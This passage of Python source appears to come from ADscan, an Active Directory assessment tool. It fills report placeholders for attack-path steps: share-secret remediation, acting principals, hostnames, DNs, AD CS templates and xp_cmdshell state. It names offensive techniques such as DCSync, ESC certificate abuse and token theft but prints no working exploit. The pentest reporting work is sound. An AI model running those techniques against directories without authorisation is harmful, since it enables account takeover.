    details: dict[str, Any], *, target: str, netbios_domain: str = ""
) -> tuple[str, str, str, str]:
    """Return the four reached-via-aware remediation bullets for a share-secret read.

    The fix is mechanism-specific, not a generic "restrict the ACL" line:

    * A proven GUEST-session read means the file was reachable with the
      built-in Guest account. Closing it means removing BOTH the ``Everyone``
      AND the explicit ``Guest``/``Guests`` READ grant, on BOTH the share ACL
      and the underlying NTFS DACL (either one left in place still lets the
      guest logon through), and disabling the Guest account itself so guest
      logon cannot be re-enabled as a workaround.
    * A proven NULL-session read means the file was reachable with no logon at
      all. That is a server-level null-session policy, not an ACE the share
      ACL carries, so closing it means the ``RestrictNullSessAccess`` /
      ``NullSessionShares`` / ``EveryoneIncludesAnonymous`` registry settings,
      not an ACL edit.
    * An ordinary authenticated read is closed the conventional way: tighten
      the share and NTFS ACLs to the accounts that actually need access.

    The trailing two bullets (remove the file, rotate the secret) are
    identical across mechanisms, since the exposed credential itself must
    always be treated as compromised once it has been found. The concrete
    share name ADscan discovered is woven into the PowerShell so the client
    gets a command they can paste as written, rather than a template with a
    blank to fill in; when no share name was captured, the sentence degrades
    to a plain description of the affected share instead of a broken command.
    The group the tightened ACL grants is the one object here the assessment
    cannot know, so it stays a fill-in on the assessed directory's own flat
    name (see :func:`_authorized_group_placeholder`).
    """
    return _prose.share_secret_remediation_bullets(
        unauthenticated=notes_are_unauthenticated_reachable(details),
        guest=reached_via_from_notes(details) == REACHED_VIA_GUEST_SESSION,
        share=_first_share_name(details),
        authorized_group=_authorized_group_placeholder(netbios_domain),
        target=target,
    )


#: Groups every domain account belongs to: any account, the scan's own included,
#: holds a right granted to one of them, so the scan account is a correct actor.
_BROAD_MEMBERSHIP_GROUPS: frozenset[str] = frozenset(
    {"domain users", "authenticated users", "everyone", "users"}
)


def _executing_principal_value(
    *,
    user: str,
    source_samaccountname: str,
    source_dn: str,
    source_label: str,
    source_object_class: str,
    auth_user: str,
    member_example: str = "",
) -> str:
    """The account a command authenticates as to exercise this step's right.

    The owned principal the executor ran as wins. Otherwise the source itself,
    unless the source is a GROUP: a group cannot authenticate, so a ``-u`` built
    from it is not runnable. A right held by a group every account belongs to
    (Domain Users, Authenticated Users, Everyone) is held by the scan's own
    account too, which is then the honest actor. Any other group is a known
    member the engine stamped from the membership SSOT (``member_example``,
    ``affected_assets_struct.stamp_step_source_member``, a controlled member
    first), and degrades to an obvious fill-in naming what is needed when none
    is known. Same rule as ``adscan_core.reporting.command_principal``.
    """
    if user:
        return user
    name = (source_samaccountname or source_label.split("@", 1)[0]).strip()
    if source_object_class == "group" or name.lower() in _BROAD_MEMBERSHIP_GROUPS:
        if name.lower() in _BROAD_MEMBERSHIP_GROUPS and auth_user:
            return auth_user
        if name.lower() not in _BROAD_MEMBERSHIP_GROUPS and member_example.strip():
            return member_example.strip()
        return "<member_of_the_source_group>"
    return source_samaccountname or source_dn or source_label


#: Public name for the finding-level resolver (``finding_runbook``).
executing_principal_value = _executing_principal_value


#: Relations whose authored prose and commands mean "the computer the technique
#: ran on" by ``{target}``. On a domain controller their step targets the
#: domain's built-in Administrators and the computer travels in the notes, so
#: the placeholders are filled from the notes, never from the target node.
_HOST_NAMED_RELATIONS: frozenset[str] = frozenset(
    {
        "gpoimmediatetask",
        "mssqlseimpersonateescalation",
        "mssqltokentheftescalation",
    }
)


def _step_with_host_as_target(step: dict[str, Any]) -> dict[str, Any]:
    """``step`` with the host of its notes standing in as its target, when it has one.

    Only for :data:`_HOST_NAMED_RELATIONS`, and only when the step carries a
    host that is not its target node (``_step_host_label``). The narrative, the
    verify and remediation commands and every identity placeholder then name the
    computer (label, sAMAccountName, DNS name, DN), the way an AD CS step keeps
    its template and CA when its target is a group. Any other step is returned
    as is.
    """
    details = step.get("details") if isinstance(step.get("details"), dict) else {}
    relation = str(step.get("action") or step.get("relation") or step.get("type") or "")
    key = "".join(ch for ch in relation.lower() if ch.isalnum())
    if key not in _HOST_NAMED_RELATIONS or not _step_host_label(step):
        return step
    host_label = str(details.get("target_host") or "").strip()
    rehomed = dict(details)
    rehomed["to"] = host_label
    rehomed["target_label"] = host_label
    rehomed["target_kind"] = "Computer"
    rehomed["target_dn"] = str(details.get("target_host_dn") or "").strip()
    rehomed["target_samaccountname"] = str(
        details.get("target_host_samaccountname") or ""
    ).strip()
    rehomed["target_dnshostname"] = str(details.get("target_host_dnshostname") or "").strip()
    rehomed.pop("display_to", None)
    rehomed.pop("target_sid", None)
    return {**step, "details": rehomed, "to": host_label, "target": host_label}


def _adcs_marked_templates_for_step(step: dict[str, Any], details: Any) -> str:
    """The step's templates marked with authority and instance state, or ``""``."""
    try:
        from adscan_core.reporting.adcs_step_instances import (  # noqa: PLC0415
            finding_step_instances,
            marked_template_names,
        )

        notes = dict(details) if isinstance(details, Mapping) else {}
        if not notes.get("status"):
            notes["status"] = step.get("status") or ""
        from adscan_core.reporting.i18n import format_list  # noqa: PLC0415

        marked = marked_template_names(finding_step_instances(notes))
        return format_list(marked) if len(marked) > 1 else ""
    except Exception as exc:  # noqa: BLE001 - the plain names still read correctly
        from adscan_core import telemetry  # noqa: PLC0415
        from adscan_core.rich_output import print_exception  # noqa: PLC0415

        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return ""


def _prose_placeholders(placeholders: dict[str, str]) -> dict[str, str]:
    """Placeholders for client PROSE: ``{template}`` names each instance and its state."""
    marked = placeholders.get("template_marked") or ""
    if not marked:
        return placeholders
    return {**placeholders, "template": marked}


def _extract_step_placeholders(step: dict[str, Any]) -> dict[str, str]:
    """Extract placeholder values from a raw attack-path step dict."""
    step = _step_with_host_as_target(step)
    details = step.get("details") if isinstance(step.get("details"), dict) else {}

    def _get_display(
        primary_keys: tuple[str, ...], fallback_keys: tuple[str, ...]
    ) -> str:
        for k in primary_keys:
            v = details.get(k) if isinstance(details, dict) else None
            if isinstance(v, str) and v.strip():
                return v.strip()
        for k in fallback_keys:
            v = step.get(k)
            if isinstance(v, str) and v.strip():
                return v.strip()
        return ""

    source = _get_display(("from", "source_username", "source"), ("source", "from"))
    target = _get_display(
        ("display_to", "to", "target_username", "target"),
        ("target", "to", "display_to"),
    )
    # Well-known / synthetic principal labels must never reach client prose as a
    # raw ``S-1-...`` SID or with the synthetic ``@WELLKNOWN`` realm suffix, and a
    # REAL directory principal must read as a consultant writes it in a SENTENCE:
    # the human-cased sAMAccountName (``michael.wrightson``, ``Backup Operators``),
    # never the collector's shouting UPN label (``MICHAEL.WRIGHTSON@CICADA.HTB``)
    # and never a ``@domain`` suffix on a group or in single-domain prose. The
    # prose SSOT resolves both ONCE here, so every catalog surface — remediation,
    # verify, narrative — inherits a clean {source}/{target}. The fully-qualified
    # IDENTIFIER form stays available for command ARGUMENTS via source_identity /
    # *_dn below; this prose slot is display-only.
    try:
        from adscan_internal.services.well_known_principals import (
            humanize_principal_for_prose,
        )

        _report_domain = (
            str(details.get("domain") or "").strip()
            if isinstance(details, dict)
            else ""
        )
        source = humanize_principal_for_prose(
            label=source,
            samaccountname=(
                str(details.get("source_samaccountname") or "").strip()
                if isinstance(details, dict)
                else ""
            ),
            kind=(
                str(details.get("source_kind") or "").strip()
                if isinstance(details, dict)
                else ""
            ),
            report_domain=_report_domain,
        )
        target = humanize_principal_for_prose(
            label=target,
            samaccountname=(
                str(details.get("target_samaccountname") or "").strip()
                if isinstance(details, dict)
                else ""
            ),
            kind=(
                str(details.get("target_kind") or "").strip()
                if isinstance(details, dict)
                else ""
            ),
            report_domain=_report_domain,
        )
    except Exception:  # pragma: no cover - humanization is best-effort
        pass
    if not source:
        source = _prose.source_fallback()
    if not target:
        target = _prose.target_fallback()

    # A host-scoped step (a credential dump, a borrowed session) is drawn
    # ``user -> user`` when it acts on a signed-in account's material, so its
    # {target} is a USER while every sentence written for it means the HOST
    # ("reaches SYSTEM on {target}"). The engine resolves that host from the
    # chain once (``remediability.refine_chain_remediability``, the same
    # resolution the remediation verb uses) and records it on the step; the
    # prose and the host-name commands read it here, so the narrative, the
    # command and the fix name one host.
    _execution_host = ""
    _execution_host_name = ""
    if isinstance(details, dict):
        try:
            from adscan_internal.services.remediability import (  # noqa: PLC0415
                HOST_SCOPED_RELATIONS,
            )

            _relation_key = str(
                step.get("action") or step.get("relation") or step.get("type") or ""
            ).strip().lower()
            if (
                _relation_key in HOST_SCOPED_RELATIONS
                and str(details.get("target_kind") or "").strip().lower() != "computer"
            ):
                _execution_host = str(details.get("execution_host") or "").strip()
                _host_sam = str(details.get("execution_host_samaccountname") or "").strip()
                _execution_host_name = str(
                    details.get("execution_host_dnshostname") or ""
                ).strip() or (_host_sam[:-1] if _host_sam.endswith("$") else "")
        except Exception:  # pragma: no cover - never break rendering over this
            _execution_host = ""
    if _execution_host:
        target = _execution_host

    # {actor} — WHO ACTS in this step, which is NOT always the step's source
    # object. An edge records the object the privilege hangs off (an ACE holder,
    # the group whose membership grants the right, a well-known identity), and
    # that object is the right subject of a REMEDIATION sentence. It is the wrong
    # subject of an "acts" sentence when it is a collective: a group cannot act,
    # only a member can, so a narrative built on {source} could state that a
    # group controls its own member. {source} therefore keeps naming the object
    # the right sits on, and the ACTING slot in a narrative uses {actor}, which
    # the SSOT resolves to the concrete principal when one is known (the step's
    # executed actor, or the member carried forward through the chain) and
    # degrades to "a member of <collective>" when it genuinely is not. For a
    # source that already names one individual, {actor} IS {source}, so that
    # prose is byte-identical.
    actor = source
    try:
        from adscan_internal.services.step_actor_resolution import (
            resolve_step_actor,
            source_is_collective_principal,
        )
        from adscan_internal.services.well_known_principals import (
            humanize_principal_for_prose,
        )

        resolved_actor = resolve_step_actor(details)
        if resolved_actor is not None:
            _actor_label, _actor_sam, _actor_kind = resolved_actor
            actor = (
                humanize_principal_for_prose(
                    label=_actor_label,
                    samaccountname=_actor_sam,
                    kind=_actor_kind,
                    report_domain=(
                        str(details.get("domain") or "").strip()
                        if isinstance(details, dict)
                        else ""
                    ),
                )
                or _actor_label
            )
        elif source_is_collective_principal(details):
            # Honest: ADscan did not identify which member acted, and every
            # member could have. Naming the collective in the acting slot would
            # claim a group acted on its own member.
            actor = _prose.member_of(source)
    except Exception:  # pragma: no cover - actor resolution is best-effort
        actor = source

    relation_raw = step.get("action") or step.get("relation") or step.get("type") or ""
    # Human-formatted label from the shared vocabulary (lazy import to avoid a
    # circular dep at module load; the module itself is LITE-safe).
    try:
        from adscan_internal.services.attack_relation_labels import (
            format_relation_label,
        )

        relation_label = format_relation_label(str(relation_raw))
    except Exception:
        relation_label = str(relation_raw or "Step")

    # ADCS certificate-template name for the {template} placeholder (ESC1-ESC16
    # narratives + remediation). The step details rarely carry a flat "template"
    # string — the ADCS surface stores the abused template under
    # templates_summary / templates / vulnerable_resources — so resolve via the
    # SSOT extractor first, then fall back to the flat key. Reading only the flat
    # "template" key rendered a blank slot ("on template , ...") in the ESC1 step
    # remediation even though Section 03 prints the name.
    template = ""
    if isinstance(details, dict):
        try:
            from adscan_internal.services.adcs_path_display import (
                extract_adcs_template_names,
            )

            template = ", ".join(extract_adcs_template_names(details))
        except Exception:
            template = ""
        if not template:
            tmpl = details.get("template")
            if isinstance(tmpl, str):
                template = tmpl.strip()
    # The same templates for PROSE: each with the authority it is published on
    # and its state as an instance of this step (proven, same configuration, not
    # verified), from the ONE reader of AD CS step instances. Commands keep the
    # plain {template}: a client pastes them, so they name the object only.
    template_marked = _adcs_marked_templates_for_step(step, details) if template else ""

    # MSSQL linked-server identity switch — the mapped remote login the SQL
    # session runs as on the target instance (from the edge notes spread into
    # details). Rendered so the pentester and client see WHO the effective
    # operator is (e.g. a linked-server service account), not the originating
    # user. Degrades to a client-safe generic phrase when the concrete login is
    # not known, so the templates never leak a literal placeholder.
    execution_identity = ""
    if isinstance(details, dict):
        execution_identity = str(
            details.get("execution_identity") or details.get("remote_login") or ""
        ).strip()
    connecting_login = ""
    if isinstance(details, dict):
        connecting_login = str(details.get("connecting_login") or "").strip()

    # Environment infrastructure values for the independent-verification commands.
    # dc_ip and the domain name are NOT secrets — they are the scanned
    # environment's own coordinates — so substituting them turns the verify block
    # into a command the client can paste and run against their DC, instead of
    # one carrying literal {dc_ip}/<domain> tokens they must fill in by hand. The
    # render seams (report, attack-path snapshot, attack-graph edge bake) stamp
    # the real dc_ip (resolved via the resolve_dc_ip SSOT) and domain into the
    # step details before this runs; when a seam has neither (a LITE/runtime
    # context, or a synthetic per-relation edge bake), the fallback keeps the
    # literal angle-bracket token so the command stays valid and copyable.
    #
    # SECURITY: <user> and <password> are deliberately NOT resolved here. <password> is
    # the client's credential and must NEVER be written into a command that lands
    # in a PDF or the web CTEM. <user> is ambiguous (attacker vs auditor vs the
    # step's own principal) so it stays a literal placeholder the operator fills
    # in; the step's concrete principal is already exposed through {source}.
    dc_ip = ""
    domain = ""
    if isinstance(details, dict):
        dc_ip = str(details.get("dc_ip") or "").strip()
        domain = str(details.get("domain") or "").strip()

    # NetBIOS (flat) domain for the NT-account form a runnable command needs.
    # An ``NTAccount`` / dsacls principal must be qualified with the NetBIOS
    # name (``HTB\Account Operators``), NEVER the DNS name (``htb.local\...``,
    # which Windows rejects) and NEVER a literal ``<domain>`` token. Prefer the
    # real flat name stamped by the render seam (sourced from the workspace's
    # persisted ``netbios`` field); otherwise derive it from the DNS domain —
    # the first DNS label uppercased (``htb.local`` -> ``HTB``), which is the
    # flat name for the overwhelming majority of directories. The DNS ``domain``
    # placeholder stays the FQDN for the ``-d``/``@domain`` argument forms.
    netbios_domain = ""
    if isinstance(details, dict):
        netbios_domain = str(details.get("netbios_domain") or "").strip()
    if not netbios_domain and domain:
        first_label = domain.split(".")[0].strip()
        if first_label:
            netbios_domain = first_label.upper()

    # The domain's default naming-context DN for the ``{domain_dn}`` placeholder
    # (DCSync verify commands, domain-head ACL reads). NOT a secret — it is the
    # scanned domain's own coordinate — so a runnable ``get object DC=htb,DC=local``
    # is far better than a literal ``<domain-dn>`` token the client must fill in by
    # hand. Prefer a DN the render seam stamped (``domain_dn`` / a domain-head
    # ``target_dn``); otherwise derive it from the DNS domain (``htb.local`` ->
    # ``DC=htb,DC=local``). Degrades to an honest angle-bracket fill-in when the
    # domain is unknown (a synthetic edge bake), never a silently-wrong value.
    domain_dn = ""
    if isinstance(details, dict):
        domain_dn = str(details.get("domain_dn") or "").strip()
    if not domain_dn and domain:
        _labels = [part.strip() for part in domain.split(".") if part.strip()]
        if _labels:
            domain_dn = ",".join(f"DC={label}" for label in _labels)

    # xp_cmdshell execution plan — whether OS-command execution is already
    # available on the instance or the attacker must enable it first (and revert
    # it afterward). Carried from the overlay notes into details. Always resolves
    # to a non-empty client-safe clause so the template never leaks a literal
    # placeholder; degrades to a neutral phrase when the state is unknown.
    xp_cmdshell_plan = _prose.xp_cmdshell_plan(
        already_enabled=isinstance(details, dict) and bool(details.get("xp_cmdshell_already_enabled")),
        requires_enable=isinstance(details, dict) and bool(details.get("requires_enable")),
    )

    # The GPP narrative's access clause is honest about WHO could read the
    # SYSVOL file: for a read proven over an unauthenticated null/guest session
    # there were no credentials at all, so the clause must not claim a domain
    # account was required (a client-facing honesty defect against the proven
    # null-session read). Unused by every other relation's template.
    # ``source=actor``: this clause names WHO could read the file, an acting
    # slot, so it takes the acting principal and never a collective label.
    gpp_access_clause = _gpp_access_clause(
        details if isinstance(details, dict) else {}, source=actor, target=target
    )

    # The PasswordInShare narrative's access clause and remediation both need
    # to know HOW the file was reached (guest session / null session /
    # authenticated) so a proven credential-less read is neither understated
    # ("any authenticated user") nor closed with the wrong fix (an ACL edit
    # for a null session, a registry edit for a guest-session ACE). Unused by
    # every other relation's template.
    _share_secret_details = details if isinstance(details, dict) else {}
    # ``source=actor``: an acting slot (who reached the file), same as the GPP
    # clause above. The remediation fragments below keep the SOURCE object,
    # which is what an ACL/account fix has to name.
    share_secret_access_clause = _share_secret_access_clause(
        _share_secret_details, source=actor, target=target
    )
    (
        share_secret_access_removal,
        share_secret_account_hardening,
        share_secret_file_removal,
        share_secret_rotation,
    ) = _share_secret_remediation_clauses(
        _share_secret_details, target=target, netbios_domain=netbios_domain
    )

    # REAL, machine-resolvable object identifiers for the independent-
    # verification commands (verify_windows / verify_linux). {source}/{target}
    # above are the humanized, realm-qualified DISPLAY labels — correct for
    # prose ("GenericAll grants {source} full control over {target}"), but
    # NOT what an LDAP filter value or a -ComputerName argument needs: a real
    # sAMAccountName is neither uppercased nor suffixed with "@REALM", and a
    # computer's real hostname is not its sAMAccountName at all. These are
    # sourced from the graph node's own properties, stamped into ``details``
    # by attack_graph_service.path_to_display_record (the SSOT with the node
    # in hand). Absent on an older workspace / a synthetic step with no graph
    # node → degrade to an HONEST angle-bracket fill-in token, never a
    # command that silently matches nothing because it was built from the
    # display label instead.
    def _real_dn(prefix: str) -> str:
        return (
            str(details.get(f"{prefix}_dn") or "").strip()
            if isinstance(details, dict)
            else ""
        )

    def _real_samaccountname(prefix: str) -> str:
        return (
            str(details.get(f"{prefix}_samaccountname") or "").strip()
            if isinstance(details, dict)
            else ""
        )

    def _real_dnshostname(prefix: str) -> str:
        return (
            str(details.get(f"{prefix}_dnshostname") or "").strip()
            if isinstance(details, dict)
            else ""
        )

    def _identity_placeholder(prefix: str) -> str:
        # Prefer the real sAMAccountName (what Get-ADUser/Get-ADComputer and
        # bloodyAD's `get object` expect); the DN is also a valid -Identity
        # value when no sAMAccountName is carried (e.g. an OU or the domain
        # head has no sAMAccountName but does have a DN).
        return (
            _real_samaccountname(prefix)
            or _real_dn(prefix)
            or f"<{prefix}-object-name>"
        )

    def _dn_placeholder(prefix: str) -> str:
        return _real_dn(prefix) or f"<{prefix}-distinguished-name>"

    def _hostname_placeholder(prefix: str) -> str:
        # A computer's dNSHostName is the real FQDN. When only the
        # sAMAccountName is known, its NetBIOS/short computer name is the
        # sAMAccountName with the trailing "$" stripped — a valid -ComputerName
        # value, unlike the sAMAccountName itself (which Windows never accepts
        # with the "$" as a hostname).
        sam = _real_samaccountname(prefix)
        short_from_sam = sam[:-1] if sam.endswith("$") else ""
        return _real_dnshostname(prefix) or short_from_sam or f"<{prefix}-hostname>"

    def _ad_drive_path(prefix: str) -> str:
        """The ``AD:`` drive path of an object, for ``Get-Acl "AD:..."``."""
        dn = _real_dn(prefix)
        if dn:
            return f"AD:{dn}"
        sam = _real_samaccountname(prefix)
        if sam:
            return (
                f"AD:$((Get-ADObject -LDAPFilter '(sAMAccountName={sam})')"
                ".DistinguishedName)"
            )
        return f"AD:<{prefix}-distinguished-name>"

    def _dn_resolution_snippet(prefix: str) -> str:
        """A ready ``$dn = ...`` PowerShell line resolving this object's DN.

        Assigns the real DN directly when known (no LDAP round trip needed),
        falls back to the sAMAccountName-filter idiom when only that is
        known, and otherwise emits a syntactically valid assignment carrying
        an explicit fill-in token plus an instructive comment — never a
        filter built from the display label, which would silently return
        nothing.
        """
        dn = _real_dn(prefix)
        if dn:
            return f"$dn = '{dn}'"
        sam = _real_samaccountname(prefix)
        if sam:
            return (
                f"$dn = (Get-ADObject -LDAPFilter '(sAMAccountName={sam})')"
                ".DistinguishedName"
            )
        # No inline comment: a command in a deliverable carries none. The
        # unresolved token is itself the instruction, and the structured
        # renderer lists it as unfilled.
        return f"$dn = '<{prefix}-distinguished-name>'"

    # Object-class-aware ACL-abuse selection. The TARGET's real object class
    # (group / user / computer / domain) decides the abuse VERB and the object-class
    # NOUN, so a group is narrated as a group and abused with AddMember — never with
    # the user-only password reset / Shadow Credentials / SPN (finding B). The class
    # is read from the stamped ``target_kind`` first, then group-execution signals,
    # then the label heuristic (which is only trusted to assert group/computer/domain,
    # never to default to "user"); an unknown class degrades to class-agnostic prose.
    _details_map = details if isinstance(details, dict) else {}
    target_object_class = _resolve_target_object_class(_details_map, target)
    source_object_class = _normalize_object_class(
        str(_details_map.get("source_kind") or "")
    )
    acl_abuse_clause, acl_abuse_short = _acl_abuse_prose(target_object_class, target)
    acl_abuse_manual = _acl_abuse_manual_block(target_object_class)
    # Object-class-aware REMEDIATION fragments (the residual of the narrative fix):
    # the sub-rights a full-control / write ACE carries, the scoped alternative, and
    # the residue check — all in the TARGET's object-class terms, never the
    # user-only primitives against a group. Fully substituted here (target DN /
    # NetBIOS already spliced) because they are placeholder VALUES str.format does
    # not re-expand.
    acl_remediation = _acl_remediation_fragments(
        target_object_class,
        target=target,
        target_dn=_dn_placeholder("target"),
        netbios_domain=netbios_domain or "<netbios_domain>",
    )
    # Verification / exploit command coordinates beyond dc_ip/domain. None of
    # them is a secret, so each is filled from the scan when it recorded one and
    # otherwise degrades to an honest ``<...>`` fill-in the structured renderer
    # lists as unfilled.
    #   dc_fqdn           -- the DC's DNS name, the Kerberos SPN host a ``-k``
    #                        invocation needs (stamped from ``resolve_dc_fqdn``).
    #   auth_user         -- the account the SCAN authenticated as, the natural
    #                        principal for a read-only verify query.
    #   ca_name           -- the abused certificate authority (ESC enrollments).
    #   impersonated_user -- the privileged principal an ESC enrollment or a
    #                        delegation step impersonates.
    #   target_spn        -- the first SPN registered on a roastable account.
    dc_fqdn = ""
    auth_user = ""
    ca_name = ""
    impersonated_user = ""
    target_spn = ""
    ca_host = ""
    if isinstance(details, dict):
        dc_fqdn = str(details.get("dc_fqdn") or "").strip()
        auth_user = str(details.get("scan_principal") or "").strip()
        try:
            from adscan_internal.services.adcs_path_display import (
                extract_adcs_authority_names,
            )

            _authorities = extract_adcs_authority_names(details)
            ca_name = _authorities[0] if _authorities else ""
        except Exception:  # pragma: no cover - CA extraction is best-effort
            ca_name = ""
        ca_name = ca_name or str(details.get("ca_name") or "").strip()
        # The CA host only when it is the host of THIS authority (the graph
        # stamps the domain's enumerated CA and its host together).
        _env_ca = str(details.get("ca_name") or "").strip()
        if ca_name and _env_ca and ca_name.casefold() == _env_ca.casefold():
            ca_host = str(details.get("ca_host") or "").strip()
        impersonated_user = str(
            details.get("impersonated_user")
            or details.get("target_user")
            or details.get("impersonated_principal_hint")
            or ""
        ).strip()
        if " " in impersonated_user:
            # A free-text hint ("DC computer account") is not an account name.
            impersonated_user = ""
        _spns = details.get("serviceprincipalnames") or details.get("spns")
        if isinstance(_spns, (list, tuple)):
            target_spn = next(
                (str(v).strip() for v in _spns if str(v or "").strip()), ""
            )
        elif isinstance(_spns, str):
            target_spn = _spns.strip()
        target_spn = target_spn or str(details.get("spn") or "").strip()

    return {
        "source": source,
        "target": target,
        # The ACTING principal (see the {actor} block above). Equals {source}
        # whenever the source already names one individual.
        "actor": actor,
        "source_type": _prose.object_noun(_typed_object_noun(source_object_class, source)),
        "target_type": _prose.object_noun(_typed_object_noun(target_object_class, target)),
        # Object-class-aware ACL-abuse fragments (see _acl_abuse_prose / block).
        "acl_abuse_clause": acl_abuse_clause,
        "acl_abuse_short": acl_abuse_short,
        "acl_abuse_manual": acl_abuse_manual,
        # Object-class-aware ACL-remediation fragments (see _acl_remediation_fragments).
        "acl_full_control_rationale": acl_remediation["acl_full_control_rationale"],
        "acl_scoped_grant_example": acl_remediation["acl_scoped_grant_example"],
        "acl_inheritance_hardening": acl_remediation["acl_inheritance_hardening"],
        "genericwrite_attr_rationale": acl_remediation["genericwrite_attr_rationale"],
        "genericwrite_written_check": acl_remediation["genericwrite_written_check"],
        "genericwrite_residue_sweep": acl_remediation["genericwrite_residue_sweep"],
        "genericwrite_audit": acl_remediation["genericwrite_audit"],
        "gpp_access_clause": gpp_access_clause,
        "share_secret_access_clause": share_secret_access_clause,
        "share_secret_access_removal": share_secret_access_removal,
        "share_secret_account_hardening": share_secret_account_hardening,
        "share_secret_file_removal": share_secret_file_removal,
        "share_secret_rotation": share_secret_rotation,
        # Degrade to a neutral phrase so an ADCS step remediation never renders a
        # blank "on template , ..." slot when the name could not be resolved.
        "template": template or _prose.template_fallback(),
        "template_marked": template_marked,
        "relation": relation_label,
        "execution_identity": execution_identity or _prose.execution_identity_fallback(),
        "connecting_login": connecting_login or _prose.connecting_login_fallback(),
        "xp_cmdshell_plan": xp_cmdshell_plan,
        # Degrade to the literal angle-bracket token when the seam had no value,
        # so the verify command is still valid and copyable (never "None").
        "dc_ip": dc_ip or "<dc_ip>",
        "domain": domain or "<domain>",
        "dc_fqdn": dc_fqdn or "<dc_fqdn>",
        "auth_user": auth_user or "<user>",
        # The template as a COMMAND argument: the real CN, or an honest fill-in.
        # ``{template}`` above degrades to readable prose for sentences, which
        # must never land inside a command.
        "template_name": template.split(", ")[0] if template else "<template_name>",
        # The ``AD:`` drive path of the target for ``Get-Acl``: its real DN, or a
        # sAMAccountName lookup when only that is known.
        "target_ad_path": _ad_drive_path("target"),
        "ca_name": ca_name or "<ca_name>",
        "ca_host": ca_host or "<ca_host>",
        "impersonated_user": impersonated_user or "<privileged_user>",
        "target_spn": target_spn or "<target_spn>",
        # The NT-account (backslash) form for dsacls / NTAccount principals.
        "netbios_domain": netbios_domain or "<netbios_domain>",
        # The domain's naming-context DN (see derivation above); honest fill-in
        # when the domain is unknown so the command stays valid and copyable.
        "domain_dn": domain_dn or "<domain-distinguished-name>",
        # The OWNED principal that actually EXECUTES the step — the value a
        # ``-u`` / auth argument in a manual command needs. For a group-source
        # ACL edge the display ``source`` is the group (which cannot
        # authenticate); the real actor is the owned member the executor ran as,
        # carried in ``details['user']`` (e.g. ``svc-alfresco``). Falls back to
        # the source's real sAMAccountName / DN, then to the source display label
        # as a last resort so a plain sAMAccountName-shaped label still renders.
        "executing_principal": _executing_principal_value(
            user=(
                str(details.get("user") or "").strip()
                if isinstance(details, dict)
                else ""
            ),
            source_samaccountname=_real_samaccountname("source"),
            source_dn=_real_dn("source"),
            source_label=source,
            source_object_class=source_object_class,
            auth_user=auth_user,
            member_example=(
                str(details.get("source_member_example") or "").strip()
                if isinstance(details, dict)
                else ""
            ),
        ),
        # Real, machine-resolvable identifiers — see the helpers above.
        # Consumed by verify_windows/verify_linux AND by manual command
        # ARGUMENTS (never narrative/remediation prose, which keeps the readable
        # display label).
        "source_identity": _identity_placeholder("source"),
        # The domain GROUP that holds the right, as a command argument: the
        # source itself when the source is a group (the scan knows it), an
        # honest fill-in otherwise. A command never shows a placeholder for a
        # group the directory already named.
        "source_group": (
            (_real_samaccountname("source") or source)
            if source_object_class == "group" and (_real_samaccountname("source") or source)
            else "<workstation-admins-group>"
        ),
        "target_identity": _identity_placeholder("target"),
        "source_dn": _dn_placeholder("source"),
        "target_dn": _dn_placeholder("target"),
        "source_hostname": _hostname_placeholder("source"),
        # The host a host-scoped step runs on, when its target is a user (see
        # the {target} override above), so ``-ComputerName`` is a host the scan
        # knew rather than a ``<target-hostname>`` fill-in.
        "target_hostname": _execution_host_name or _hostname_placeholder("target"),
        "source_dn_resolution": _dn_resolution_snippet("source"),
        "target_dn_resolution": _dn_resolution_snippet("target"),
    }


#: Sentence terminators that do NOT end a sentence, so the lead-sentence
#: derivation below does not cut a narrative in the middle of one. These are the
#: abbreviations and identifiers that legitimately carry a period inside AD
#: prose: attribute names (``ms-Mcs-AdmPwd``), object identifiers, hostnames and
#: domains (``MEEREEN.ESSOS.LOCAL``), and the usual Latin abbreviations.
_ABBREVIATIONS_WITH_PERIOD: tuple[str, ...] = (
    "e.g.",
    "i.e.",
    "etc.",
    "vs.",
    "cf.",
    "approx.",
    "Inc.",
    "Ltd.",
    "No.",
)

_SENTENCE_END = re.compile(r"(?<=[.!?])\s+(?=[A-Z(])")


def lead_sentence(text: str) -> str:
    """Return the first sentence of a narrative, or the whole thing if it is one.

    The catalog's technique narratives share a shape by convention: the opening
    sentence states what THIS principal can do to THIS target — the fact that is
    particular to one step — and everything after it explains the mechanism,
    which is identical wherever the technique appears. That shape is what lets a
    report explain a technique once and still show, on every route that uses it,
    which principals it was used between.

    Splitting is conservative: a period inside a hostname, a domain, an AD
    attribute name or a common abbreviation does not end a sentence, and a text
    with no detectable break is returned whole rather than truncated. The worst
    case is therefore a short form that is longer than ideal, never a sentence
    cut in half in a client's report.

    Args:
        text: A rendered narrative.

    Returns:
        The first sentence including its terminator, or ``text`` unchanged.
    """
    stripped = (text or "").strip()
    if not stripped:
        return ""
    for match in _SENTENCE_END.finditer(stripped):
        head = stripped[: match.start()]
        # A period that closes an abbreviation, an initial, or a dotted
        # identifier (``ms-Mcs-AdmPwd``, ``MEEREEN.ESSOS.LOCAL``) is not a
        # sentence break — keep reading.
        if any(head.endswith(abbr) for abbr in _ABBREVIATIONS_WITH_PERIOD):
            continue
        # A single capital before the period is an initial, not a sentence end.
        if re.search(r"(?:^|[\s(])[A-Z]\.$", head):
            continue
        return head
    return stripped


# ── Report language: the step catalog's translation overlays ────────────────
# Every render function below merges the overlay of the active report language
# into the entry BEFORE any placeholder is substituted
# (``adscan_core.reporting.i18n.catalog_overlay``), so a translated sentence
# names the step's real principals exactly as the English one does. With no
# language scope open (the scan writers, the web backend) nothing changes.

_STEP_OVERLAY_CATALOG = "attack_step_catalog"


def _step_overlay_packages() -> dict[str, Any]:
    """Language code to its overlay package of this catalog.

    Static imports inside the function, so every build carries the overlays and
    the catalog imports without them. A new language adds one line.
    """
    import adscan_internal.services.attack_step_catalog_es as attack_step_catalog_es  # noqa: PLC0415
    import adscan_internal.services.attack_step_catalog_zh_tw as attack_step_catalog_zh_tw  # noqa: PLC0415

    return {"es": attack_step_catalog_es, "zh-TW": attack_step_catalog_zh_tw}


def step_translatable_source(entry: AttackStepCatalogEntry) -> dict[str, Any]:
    """The English source of one entry's translatable prose, as the overlay mirrors it.

    Flat on purpose: the narratives and per-edge remediation, the authored
    verification block's ``verify`` / ``exploit`` / ``references`` and the
    entry's own ``description`` / ``remediation_effort`` live in three places
    in this module, and their translations in three dicts of a chunk module.
    """
    source: dict[str, Any] = {
        "long": entry.narrative_template,
        "short": entry.short_narrative_template,
        "remediation": entry.remediation_steps,
        "description": entry.description,
